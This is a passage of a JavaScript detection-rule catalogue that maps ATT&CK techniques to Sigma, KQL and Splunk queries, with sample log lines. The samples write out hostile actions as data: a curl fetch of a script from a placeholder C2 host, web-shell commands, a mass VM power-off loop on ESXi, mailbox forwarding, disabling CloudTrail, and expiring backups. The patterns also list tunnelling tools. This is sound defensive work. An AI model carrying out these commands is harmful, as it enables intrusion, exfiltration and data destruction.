| where FileName in~ ("anydesk.exe","screenconnect.clientservice.exe","ateraagent.exe","teamviewer.exe","rustdesk.exe","splashtopstreamer.exe")
| summarize FirstSeen = min(Timestamp) by DeviceName, FileName, FolderPath`,
  spl:R`index=sysmon EventCode=1 (Image="*AnyDesk.exe" OR Image="*ScreenConnect.ClientService.exe" OR Image="*AteraAgent.exe" OR Image="*TeamViewer.exe" OR Image="*rustdesk.exe" OR Image="*SplashtopStreamer.exe")
| stats min(_time) as first_seen by Computer, Image`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-01.{D} | Image: C:\\ProgramData\\AnyDesk\\AnyDesk.exe | CommandLine: AnyDesk.exe --install C:\\ProgramData\\AnyDesk --start-with-win --silent"},
 "T1572":{src:["proc","nsm"],lvl:"high",pyr:"Tool",ls:{product:"windows",category:"process_creation"},
  det:R`selection_img:
    Image|endswith:
        - '\cloudflared.exe'
        - '\ngrok.exe'
selection_ssh:
    Image|endswith: '\ssh.exe'
    CommandLine|contains: ' -R '`,cond:"1 of selection_*",fp:["Developers using tunnels on workstations; servers should never run them"],
  kql:R`DeviceProcessEvents
| where FileName in~ ("cloudflared.exe","ngrok.exe") or (FileName =~ "ssh.exe" and ProcessCommandLine contains " -R ")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 (Image="*cloudflared.exe" OR Image="*ngrok.exe" OR (Image="*ssh.exe" CommandLine="* -R *"))
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-01.{D} | Image: C:\\Windows\\Temp\\cloudflared.exe | CommandLine: cloudflared.exe tunnel run --token <redacted>"},
 "T1090.001":{src:["proc","reg"],lvl:"medium",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection:
    Image|endswith: '\netsh.exe'
    CommandLine|contains|all:
        - 'portproxy'
        - 'add'`,cond:"selection",fp:["Network engineers testing port forwards"],
  kql:R`DeviceProcessEvents
| where FileName =~ "netsh.exe" and ProcessCommandLine has "portproxy" and ProcessCommandLine has "add"
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 Image="*netsh.exe" CommandLine="*portproxy*" CommandLine="*add*"
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-06.{D} | Image: C:\\Windows\\System32\\netsh.exe | CommandLine: netsh interface portproxy add v4tov4 listenport=50443 connectaddress=10.30.1.5 connectport=3389"},
 "T1505.003":{src:["proc","filecreate","edr"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection:
    ParentImage|endswith:
        - '\w3wp.exe'
        - '\httpd.exe'
        - '\tomcat9.exe'
        - '\php-cgi.exe'
    Image|endswith:
        - '\cmd.exe'
        - '\powershell.exe'
        - '\whoami.exe'
        - '\certutil.exe'`,cond:"selection",fp:["Web apps that legitimately shell out; baseline per application pool"],
  kql:R`DeviceProcessEvents
| where InitiatingProcessFileName in~ ("w3wp.exe","httpd.exe","tomcat9.exe","php-cgi.exe")
| where FileName in~ ("cmd.exe","powershell.exe","whoami.exe","certutil.exe")
| project Timestamp, DeviceName, InitiatingProcessFileName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 (ParentImage="*w3wp.exe" OR ParentImage="*httpd.exe" OR ParentImage="*tomcat9.exe" OR ParentImage="*php-cgi.exe") (Image="*cmd.exe" OR Image="*powershell.exe" OR Image="*whoami.exe" OR Image="*certutil.exe")
| table _time, Computer, ParentImage, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-WEB-01.{D} | ParentImage: C:\\Windows\\System32\\inetsrv\\w3wp.exe | Image: C:\\Windows\\System32\\cmd.exe | CommandLine: cmd /c whoami & ipconfig /all"},
 "T1190":{src:["waf","edge"],lvl:"high",pyr:"Artifact",ls:{category:"webserver"},
  det:R`selection:
    cs-uri-query|contains:
        - '../'
        - 'cmd='
        - 'jndi:'
        - 'union select'
    sc-status: 200`,cond:"selection",fp:["Authorized scanners and penetration tests; allowlist their sources"],
  kql:R`W3CIISLog
| where csUriQuery has_any ("../","cmd=","union select") or csUriQuery contains "jndi:"
| where scStatus == "200"
| project TimeGenerated, cIP, csMethod, csUriStem, csUriQuery`,
  spl:R`index=web (uri_query="*../*" OR uri_query="*cmd=*" OR uri_query="*union select*" OR uri_query="*jndi:*") status=200
| stats count by src_ip, uri_path`,
  log:"Web access | c-ip: {IP} | cs-method: POST | cs-uri-stem: /portal/upload.aspx | cs-uri-query: cmd=whoami | sc-status: 200 | host: {H}-WEB-01"},
 "T1087.002":{src:["proc","edr"],lvl:"medium",pyr:"Tool",ls:{product:"windows",category:"process_creation"},
  det:R`selection_adfind:
    CommandLine|contains:
        - 'objectcategory=computer'
        - 'objectcategory=person'
        - '-gcb -sc trustdmp'
selection_net:
    Image|endswith:
        - '\net.exe'
        - '\net1.exe'
    CommandLine|contains|all:
        - 'group'
        - '/domain'
        - 'admins'`,cond:"1 of selection_*",fp:["Identity administrators running inventory scripts"],
  kql:R`DeviceProcessEvents
| where ProcessCommandLine has_any ("objectcategory=computer","objectcategory=person","-gcb -sc trustdmp")
    or (FileName in~ ("net.exe","net1.exe") and ProcessCommandLine has "group" and ProcessCommandLine has "/domain" and ProcessCommandLine has "admins")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 (CommandLine="*objectcategory=computer*" OR CommandLine="*objectcategory=person*" OR CommandLine="*-gcb -sc trustdmp*" OR ((Image="*net.exe" OR Image="*net1.exe") CommandLine="*group*" CommandLine="*/domain*" CommandLine="*admins*"))
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-WKS-12.{D} | Image: C:\\Users\\Public\\af.exe | CommandLine: af.exe -f \"(objectcategory=computer)\" > c.txt"},
 "T1482":{src:["proc"],lvl:"medium",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection:
    Image|endswith: '\nltest.exe'
    CommandLine|contains:
        - '/domain_trusts'
        - '/dclist'
        - '/all_trusts'`,cond:"selection",fp:["Domain administrators troubleshooting trusts"],
  kql:R`DeviceProcessEvents
| where FileName =~ "nltest.exe" and ProcessCommandLine has_any ("/domain_trusts","/dclist","/all_trusts")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 Image="*nltest.exe" (CommandLine="*/domain_trusts*" OR CommandLine="*/dclist*" OR CommandLine="*/all_trusts*")
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-WKS-12.{D} | Image: C:\\Windows\\System32\\nltest.exe | CommandLine: nltest /domain_trusts /all_trusts"},
 "T1574.001":{src:["driver","edr"],lvl:"medium",pyr:"TTP",ls:{product:"windows",category:"image_load"},
  det:R`selection:
    ImageLoaded|contains:
        - '\Users\Public\'
        - '\ProgramData\'
        - '\AppData\Local\Temp\'
    Signed: 'false'
    Image|contains:
        - '\Users\Public\'
        - '\ProgramData\'
        - '\AppData\Local\Temp\'`,cond:"selection",fp:["Portable applications that ship unsigned DLLs"],
  kql:R`DeviceImageLoadEvents
| where FolderPath has_any (@"\Users\Public\", @"\ProgramData\", @"\AppData\Local\Temp\")
| where InitiatingProcessFolderPath has_any (@"\Users\Public\", @"\ProgramData\", @"\AppData\Local\Temp\")
| join kind=leftouter (DeviceFileCertificateInfo | project SHA1, IsSigned) on SHA1
| where IsSigned != true
| project Timestamp, DeviceName, InitiatingProcessFolderPath, FolderPath`,
  spl:R`index=sysmon EventCode=7 Signed=false (ImageLoaded="*Users*Public*" OR ImageLoaded="*ProgramData*" OR ImageLoaded="*AppData*Local*Temp*") (Image="*Users*Public*" OR Image="*ProgramData*" OR Image="*AppData*Local*Temp*")
| table _time, Computer, Image, ImageLoaded`,
  log:"Sysmon EID7 ImageLoad | Computer: {H}-WKS-07.{D} | Image: C:\\ProgramData\\Vmtools\\vmnat.exe | ImageLoaded: C:\\ProgramData\\Vmtools\\vmnatcore.dll | Signed: false"},
 "T1136.001":{src:["winsec"],lvl:"medium",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID: 4720`,cond:"selection",fp:["Provisioning by approved build scripts"],
  kql:R`SecurityEvent
| where EventID == 4720
| project TimeGenerated, Computer, SubjectUserName, TargetUserName`,
  spl:R`index=wineventlog source="XmlWinEventLog:Security" EventCode=4720
| table _time, Computer, SubjectUserName, TargetUserName`,
  log:"Security EID4720 | Computer: {H}-SRV-03.{D} | SubjectUserName: adm_{U} | TargetUserName: supp0rt_adm | Message: A user account was created."},
 "T1136.002":{src:["winsec"],lvl:"high",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID:
        - 4728
        - 4732
        - 4756
    TargetUserName:
        - 'Domain Admins'
        - 'Enterprise Admins'
        - 'Administrators'
        - 'Backup Operators'`,cond:"selection",fp:["Approved privileged access changes; reconcile with tickets"],
  kql:R`SecurityEvent
| where EventID in (4728, 4732, 4756)
| where TargetUserName in ("Domain Admins","Enterprise Admins","Administrators","Backup Operators")
| project TimeGenerated, Computer, SubjectUserName, MemberName, TargetUserName`,
  spl:R`index=wineventlog source="XmlWinEventLog:Security" EventCode IN (4728,4732,4756) TargetUserName IN ("Domain Admins","Enterprise Admins","Administrators","Backup Operators")
| table _time, Computer, SubjectUserName, MemberName, TargetUserName`,
  log:"Security EID4728 | Computer: {H}-DC-01.{D} | SubjectUserName: adm_{U} | MemberName: CN=supp0rt_adm,OU=Users | TargetUserName: Domain Admins"},
 "T1484.001":{src:["winsec"],lvl:"high",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID: 5136
    AttributeLDAPDisplayName:
        - 'gPCMachineExtensionNames'
        - 'gPCUserExtensionNames'`,cond:"selection",fp:["Group Policy administrators making planned changes"],
  kql:R`SecurityEvent
| where EventID == 5136
| extend Attr = extract(@"<Data Name=""AttributeLDAPDisplayName"">([^<]+)<", 1, EventData)
| where Attr in ("gPCMachineExtensionNames","gPCUserExtensionNames")
| project TimeGenerated, Computer, SubjectUserName, Attr`,
  spl:R`index=wineventlog source="XmlWinEventLog:Security" EventCode=5136 AttributeLDAPDisplayName IN ("gPCMachineExtensionNames","gPCUserExtensionNames")
| table _time, Computer, SubjectUserName, ObjectDN`,
  log:"Security EID5136 | Computer: {H}-DC-01.{D} | SubjectUserName: adm_{U} | ObjectClass: groupPolicyContainer | AttributeLDAPDisplayName: gPCMachineExtensionNames"},
 "T1556.006":{src:["idpaudit"],lvl:"medium",pyr:"TTP",ls:{product:"azure",service:"auditlogs"},
  det:R`selection:
    properties.message:
        - 'User registered security info'
        - 'User registered all required security info'
        - 'Admin registered security info'`,cond:"selection",fp:["New-hire onboarding and device replacement; correlate with help-desk tickets"],
  kql:R`AuditLogs
| where OperationName in ("User registered security info","User registered all required security info","Admin registered security info")
| extend UPN = tostring(TargetResources[0].userPrincipalName), IP = tostring(InitiatedBy.user.ipAddress)
| project TimeGenerated, OperationName, UPN, IP`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=AuditLogs operationName IN ("User registered security info","User registered all required security info","Admin registered security info")
| table _time, operationName, properties.targetResources{}.userPrincipalName, properties.initiatedBy.user.ipAddress`,
  log:"Entra AuditLogs | OperationName: User registered security info | Target: {U}@{D} | InitiatedBy IP: {IP} | Method: Authenticator app"},
 "T1098.003":{src:["idpaudit"],lvl:"high",pyr:"TTP",ls:{product:"azure",service:"auditlogs"},
  det:R`selection:
    properties.message:
        - 'Add member to role'
        - 'Add eligible member to role'`,cond:"selection",fp:["Planned privileged-role assignments through PIM"],
  kql:R`AuditLogs
| where OperationName in ("Add member to role","Add eligible member to role")
| extend Role = tostring(TargetResources[0].modifiedProperties[1].newValue), Target = tostring(TargetResources[0].userPrincipalName)
| project TimeGenerated, OperationName, Target, Role, InitiatedBy`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=AuditLogs operationName IN ("Add member to role","Add eligible member to role")
| table _time, operationName, properties.targetResources{}.userPrincipalName`,
  log:"Entra AuditLogs | OperationName: Add member to role | Target: {U}@{D} | Role: Global Administrator | InitiatedBy: helpdesk.t2@{D}"},
 "T1098.005":{src:["idpaudit"],lvl:"medium",pyr:"TTP",ls:{product:"azure",service:"auditlogs"},
  det:R`selection:
    properties.message:
        - 'Register device'
        - 'Add registered owner to device'`,cond:"selection",fp:["Normal device enrollment; alert when it follows an MFA reset"],
  kql:R`AuditLogs
| where OperationName in ("Register device","Add registered owner to device")
| project TimeGenerated, OperationName, InitiatedBy, TargetResources`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=AuditLogs operationName IN ("Register device","Add registered owner to device")
| table _time, operationName, properties.initiatedBy.user.userPrincipalName`,
  log:"Entra AuditLogs | OperationName: Register device | InitiatedBy: {U}@{D} | Device: DESKTOP-7Q1M2 | OS: Windows | IP: {IP}"},
 "T1556.009":{src:["idpaudit"],lvl:"high",pyr:"TTP",ls:{product:"azure",service:"auditlogs"},
  det:R`selection:
    properties.message:
        - 'Update conditional access policy'
        - 'Delete conditional access policy'`,cond:"selection",fp:["Identity team changes; require change tickets"],
  kql:R`AuditLogs
| where OperationName in ("Update conditional access policy","Delete conditional access policy")
| project TimeGenerated, OperationName, InitiatedBy, TargetResources`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=AuditLogs operationName IN ("Update conditional access policy","Delete conditional access policy")
| table _time, operationName, properties.initiatedBy.user.userPrincipalName`,
  log:"Entra AuditLogs | OperationName: Update conditional access policy | Policy: Require MFA - All users | Change: excludeUsers += {U}@{D}"},
 "T1484.002":{src:["idpaudit"],lvl:"critical",pyr:"TTP",ls:{product:"azure",service:"auditlogs"},
  det:R`selection:
    properties.message:
        - 'Set domain authentication'
        - 'Set federation settings on domain'`,cond:"selection",fp:["Planned identity-provider migrations"],
  kql:R`AuditLogs
| where OperationName in ("Set domain authentication","Set federation settings on domain")
| project TimeGenerated, OperationName, InitiatedBy, TargetResources`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=AuditLogs operationName IN ("Set domain authentication","Set federation settings on domain")
| table _time, operationName, properties.initiatedBy.user.userPrincipalName`,
  log:"Entra AuditLogs | OperationName: Set domain authentication | Domain: partner-sso.{D} | Authentication: Federated | InitiatedBy: {U}@{D}"},
 "T1528":{src:["idpaudit"],lvl:"medium",pyr:"TTP",ls:{product:"azure",service:"auditlogs"},
  det:R`selection:
    properties.message: 'Consent to application'`,cond:"selection",fp:["Users consenting to approved apps; restrict user consent"],
  kql:R`AuditLogs
| where OperationName == "Consent to application"
| extend App = tostring(TargetResources[0].displayName)
| project TimeGenerated, InitiatedBy, App, TargetResources`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=AuditLogs operationName="Consent to application"
| table _time, properties.initiatedBy.user.userPrincipalName, properties.targetResources{}.displayName`,
  log:"Entra AuditLogs | OperationName: Consent to application | User: {U}@{D} | App: Mail Sync Pro | Scopes: Mail.ReadWrite offline_access"},
 "T1098.001":{src:["idpaudit","cloud"],lvl:"high",pyr:"TTP",ls:{product:"azure",service:"auditlogs"},
  det:R`selection:
    properties.message:
        - 'Add service principal credentials'
        - 'Update application - Certificates and secrets management'`,cond:"selection",fp:["Planned secret rotation by app owners"],
  kql:R`AuditLogs
| where OperationName in ("Add service principal credentials","Update application - Certificates and secrets management")
| project TimeGenerated, OperationName, InitiatedBy, TargetResources`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=AuditLogs operationName IN ("Add service principal credentials","Update application - Certificates and secrets management")
| table _time, operationName, properties.initiatedBy.user.userPrincipalName`,
  log:"Entra AuditLogs | OperationName: Add service principal credentials | Target: ci-deploy-app | InitiatedBy: {U}@{D} | KeyType: Password"},
 "T1621":{src:["idp"],lvl:"medium",pyr:"TTP",ls:{product:"azure",service:"signinlogs"},
  det:R`selection:
    ResultType: 500121`,cond:"selection",fp:["Users with a broken authenticator app"],
  corr:{name:"Repeated MFA denials for one user",group:["UserPrincipalName"],timespan:"10m",gte:10},
  kql:R`SigninLogs
| where ResultType == "500121"
| summarize Failures = count() by UserPrincipalName, bin(TimeGenerated, 10m)
| where Failures >= 10`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=SignInLogs properties.status.errorCode=500121
| bin _time span=10m
| stats count by _time, properties.userPrincipalName
| where count>=10`,
  log:"Entra SigninLogs | UserPrincipalName: {U}@{D} | ResultType: 500121 | ResultDescription: Authentication failed during strong authentication request | IPAddress: {IP}"},
 "T1110.003":{src:["idp","logon"],lvl:"medium",pyr:"TTP",ls:{product:"azure",service:"signinlogs"},
  det:R`selection:
    ResultType: 50126`,cond:"selection",fp:["Misconfigured service accounts; mobile mail clients with stale passwords"],
  corr:{name:"Many failed sign-ins from one source",group:["IPAddress"],timespan:"10m",gte:20},
  kql:R`SigninLogs
| where ResultType == "50126"
| summarize Attempts = count(), Users = dcount(UserPrincipalName) by IPAddress, bin(TimeGenerated, 10m)
| where Attempts >= 20 and Users >= 10`,
  spl:R`index=azure sourcetype="azure:monitor:aad" category=SignInLogs properties.status.errorCode=50126
| bin _time span=10m
| stats count dc(properties.userPrincipalName) as users by _time, properties.ipAddress
| where count>=20 AND users>=10`,
  log:"Entra SigninLogs | UserPrincipalName: {U}@{D} | ResultType: 50126 | ClientAppUsed: Other clients | IPAddress: {IP}"},
 "T1564.008":{src:["mail"],lvl:"medium",pyr:"TTP",ls:{product:"m365",service:"exchange"},
  det:R`selection:
    Operation:
        - 'New-InboxRule'
        - 'Set-InboxRule'
    Parameters|contains:
        - 'MoveToFolder'
        - 'DeleteMessage'
    Parameters|contains|all:
        - 'invoice'`,cond:"selection",fp:["Users organizing vendor mail"],
  kql:R`OfficeActivity
| where Operation in ("New-InboxRule","Set-InboxRule")
| where Parameters has_any ("MoveToFolder","DeleteMessage") and Parameters has "invoice"
| project TimeGenerated, UserId, ClientIP, Parameters`,
  spl:R`index=o365 sourcetype="o365:management:activity" Operation IN ("New-InboxRule","Set-InboxRule") (Parameters{}.Name="MoveToFolder" OR Parameters{}.Name="DeleteMessage") Parameters{}.Value="*invoice*"
| table _time, UserId, ClientIP, Parameters{}.Value`,
  log:"M365 UAL | Operation: New-InboxRule | UserId: {U}@{D} | ClientIP: {IP} | Parameters: SubjectOrBodyContainsWords=invoice;payment, MoveToFolder=RSS Feeds, MarkAsRead=True"},
 "T1114.003":{src:["mail"],lvl:"high",pyr:"TTP",ls:{product:"m365",service:"exchange"},
  det:R`selection:
    Operation: 'Set-Mailbox'
    Parameters|contains: 'ForwardingSmtpAddress'`,cond:"selection",fp:["Approved forwarding for departed staff"],
  kql:R`OfficeActivity
| where Operation == "Set-Mailbox" and Parameters has "ForwardingSmtpAddress"
| project TimeGenerated, UserId, ClientIP, Parameters`,
  spl:R`index=o365 sourcetype="o365:management:activity" Operation="Set-Mailbox" Parameters{}.Name="ForwardingSmtpAddress"
| table _time, UserId, ClientIP, Parameters{}.Value`,
  log:"M365 UAL | Operation: Set-Mailbox | UserId: {U}@{D} | ClientIP: {IP} | Parameters: ForwardingSmtpAddress=smtp:ap-archive@mailbox-sync[.]example, DeliverToMailboxAndForward=True"},
 "T1098.002":{src:["mail"],lvl:"medium",pyr:"TTP",ls:{product:"m365",service:"exchange"},
  det:R`selection:
    Operation: 'Add-MailboxPermission'
    Parameters|contains: 'FullAccess'`,cond:"selection",fp:["Assistants granted delegate access by IT"],
  kql:R`OfficeActivity
| where Operation == "Add-MailboxPermission" and Parameters has "FullAccess"
| project TimeGenerated, UserId, ClientIP, Parameters`,
  spl:R`index=o365 sourcetype="o365:management:activity" Operation="Add-MailboxPermission" Parameters{}.Value="FullAccess"
| table _time, UserId, ClientIP, Parameters{}.Value`,
  log:"M365 UAL | Operation: Add-MailboxPermission | UserId: {U}@{D} | Parameters: Identity=cfo@{D}, User=svc-scan@{D}, AccessRights=FullAccess"},
 "T1685.002":{src:["cloud"],lvl:"high",pyr:"TTP",ls:{product:"aws",service:"cloudtrail"},
  det:R`selection:
    eventSource: 'cloudtrail.amazonaws.com'
    eventName:
        - 'StopLogging'
        - 'DeleteTrail'
        - 'UpdateTrail'
        - 'PutEventSelectors'`,cond:"selection",fp:["Planned logging changes by the cloud platform team"],
  kql:R`AWSCloudTrail
| where EventSource == "cloudtrail.amazonaws.com"
| where EventName in ("StopLogging","DeleteTrail","UpdateTrail","PutEventSelectors")
| project TimeGenerated, UserIdentityArn, SourceIpAddress, EventName`,
  spl:R`index=aws sourcetype="aws:cloudtrail" eventSource="cloudtrail.amazonaws.com" eventName IN ("StopLogging","DeleteTrail","UpdateTrail","PutEventSelectors")
| table _time, userIdentity.arn, sourceIPAddress, eventName`,
  log:"CloudTrail | eventSource: cloudtrail.amazonaws.com | eventName: StopLogging | userIdentity.arn: arn:aws:iam::000000000000:user/ci-deployer | sourceIPAddress: {IP}"},
 "T1136.003":{src:["cloud"],lvl:"medium",pyr:"TTP",ls:{product:"aws",service:"cloudtrail"},
  det:R`selection:
    eventSource: 'iam.amazonaws.com'
    eventName:
        - 'CreateUser'
        - 'CreateLoginProfile'`,cond:"selection",fp:["Infrastructure-as-code pipelines creating users; most orgs should use SSO instead"],
  kql:R`AWSCloudTrail
| where EventSource == "iam.amazonaws.com" and EventName in ("CreateUser","CreateLoginProfile")
| project TimeGenerated, UserIdentityArn, SourceIpAddress, EventName, RequestParameters`,
  spl:R`index=aws sourcetype="aws:cloudtrail" eventSource="iam.amazonaws.com" eventName IN ("CreateUser","CreateLoginProfile")
| table _time, userIdentity.arn, sourceIPAddress, eventName, requestParameters.userName`,
  log:"CloudTrail | eventSource: iam.amazonaws.com | eventName: CreateUser | userIdentity.arn: arn:aws:iam::000000000000:user/ci-deployer | requestParameters.userName: support-backup | sourceIPAddress: {IP}"},
 "T1537":{src:["cloud","clouddata"],lvl:"high",pyr:"TTP",ls:{product:"aws",service:"cloudtrail"},
  det:R`selection:
    eventName:
        - 'ModifySnapshotAttribute'
        - 'ModifyDBSnapshotAttribute'
        - 'ModifyDBClusterSnapshotAttribute'`,cond:"selection",fp:["Approved cross-account backup sharing"],
  kql:R`AWSCloudTrail
| where EventName in ("ModifySnapshotAttribute","ModifyDBSnapshotAttribute","ModifyDBClusterSnapshotAttribute")
| project TimeGenerated, UserIdentityArn, SourceIpAddress, EventName, RequestParameters`,
  spl:R`index=aws sourcetype="aws:cloudtrail" eventName IN ("ModifySnapshotAttribute","ModifyDBSnapshotAttribute","ModifyDBClusterSnapshotAttribute")
| table _time, userIdentity.arn, sourceIPAddress, eventName`,
  log:"CloudTrail | eventName: ModifyDBSnapshotAttribute | requestParameters: {attributeName: restore, valuesToAdd: [111122223333]} | userIdentity.arn: arn:aws:iam::000000000000:user/support-backup"},
 "T1485.001":{src:["cloud"],lvl:"high",pyr:"TTP",ls:{product:"aws",service:"cloudtrail"},
  det:R`selection:
    eventSource: 's3.amazonaws.com'
    eventName: 'PutBucketLifecycle'`,cond:"selection",fp:["Storage administrators setting retention"],
  kql:R`AWSCloudTrail
| where EventSource == "s3.amazonaws.com" and EventName == "PutBucketLifecycle"
| project TimeGenerated, UserIdentityArn, SourceIpAddress, RequestParameters`,
  spl:R`index=aws sourcetype="aws:cloudtrail" eventSource="s3.amazonaws.com" eventName="PutBucketLifecycle"
| table _time, userIdentity.arn, sourceIPAddress, requestParameters.bucketName`,
  log:"CloudTrail | eventSource: s3.amazonaws.com | eventName: PutBucketLifecycle | requestParameters.bucketName: prod-backups | Expiration: Days=1 | userIdentity.arn: arn:aws:iam::000000000000:user/support-backup"},
 "T1021.004":{src:["esxi","linux"],lvl:"high",pyr:"TTP",ls:{product:"esxi",service:"vobd"},
  det:R`selection:
    Message|contains: 'SSH access has been enabled'`,cond:"selection",fp:["Vendor support sessions; require change tickets"],
  kql:R`Syslog
| where ProcessName in ("vobd","hostd") and SyslogMessage has "SSH access has been enabled"
| project TimeGenerated, HostName, SyslogMessage`,
  spl:R`index=esxi sourcetype=vmw-syslog "SSH access has been enabled"
| table _time, host, _raw`,
  log:"ESXi vobd | host: {H}-ESX-03.{D} | Message: [UserLevelCorrelator] SSH access has been enabled."},
 "T1529":{src:["esxi","edr"],lvl:"critical",pyr:"TTP",ls:{product:"esxi",service:"shell"},
  det:R`selection:
    CommandLine|contains:
        - 'vim-cmd vmsvc/power.off'
        - 'esxcli vm process kill'`,cond:"selection",fp:["Scripted maintenance; alert when many VMs stop within minutes"],
  kql:R`Syslog
| where ProcessName == "shell"
| where SyslogMessage has_any ("vim-cmd vmsvc/power.off","esxcli vm process kill")
| summarize Commands = count() by HostName, bin(TimeGenerated, 5m)`,
  spl:R`index=esxi sourcetype=vmw-syslog ("vim-cmd vmsvc/power.off" OR "esxcli vm process kill")
| bin _time span=5m
| stats count by _time, host`,
  log:"ESXi shell.log | host: {H}-ESX-03.{D} | user: root | CommandLine: for i in $(vim-cmd vmsvc/getallvms | awk '{print $1}'); do vim-cmd vmsvc/power.off $i; done"},
 "T1059.007":{src:["proc","cicd"],lvl:"medium",pyr:"TTP",ls:{product:"linux",category:"process_creation"},
  det:R`selection:
    ParentImage|endswith:
        - '/node'
        - '/npm'
    Image|endswith:
        - '/curl'
        - '/wget'
        - '/sh'
        - '/bash'
    CommandLine|contains: 'http'`,cond:"selection",fp:["Packages that download native binaries at install; pin and mirror"],
  kql:R`DeviceProcessEvents
| where InitiatingProcessFileName in ("node","npm")
| where FileName in ("curl","wget","sh","bash") and ProcessCommandLine has "http"
| project Timestamp, DeviceName, InitiatingProcessCommandLine, ProcessCommandLine`,
  spl:R`index=linux sourcetype=linux:audit (parent_process_name=node OR parent_process_name=npm) (process_name=curl OR process_name=wget OR process_name=sh OR process_name=bash) process="*http*"
| table _time, host, parent_process, process`,
  log:"auditd EXECVE | host: build-runner-04.{D} | ppid comm: node | exe: /usr/bin/curl | argv: curl -s hxxps://{C2}/p.sh"},
 "T1218.011":{src:["proc"],lvl:"medium",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection:
    Image|endswith: '\rundll32.exe'
    CommandLine|contains:
        - '\Users\Public\'
        - '\ProgramData\'
        - '\AppData\Local\Temp\'`,cond:"selection",fp:["Installers that run DLLs from temp folders"],
  kql:R`DeviceProcessEvents
| where FileName =~ "rundll32.exe"
| where ProcessCommandLine has_any (@"\Users\Public\", @"\ProgramData\", @"\AppData\Local\Temp\")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 Image="*rundll32.exe" (CommandLine="*Users*Public*" OR CommandLine="*ProgramData*" OR CommandLine="*AppData*Local*Temp*")
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-WKS-04.{D} | Image: C:\\Windows\\System32\\rundll32.exe | CommandLine: rundll32.exe C:\\Users\\Public\\a.dll,Start"}
};
function detProfile(id){return DET[id]||null;}
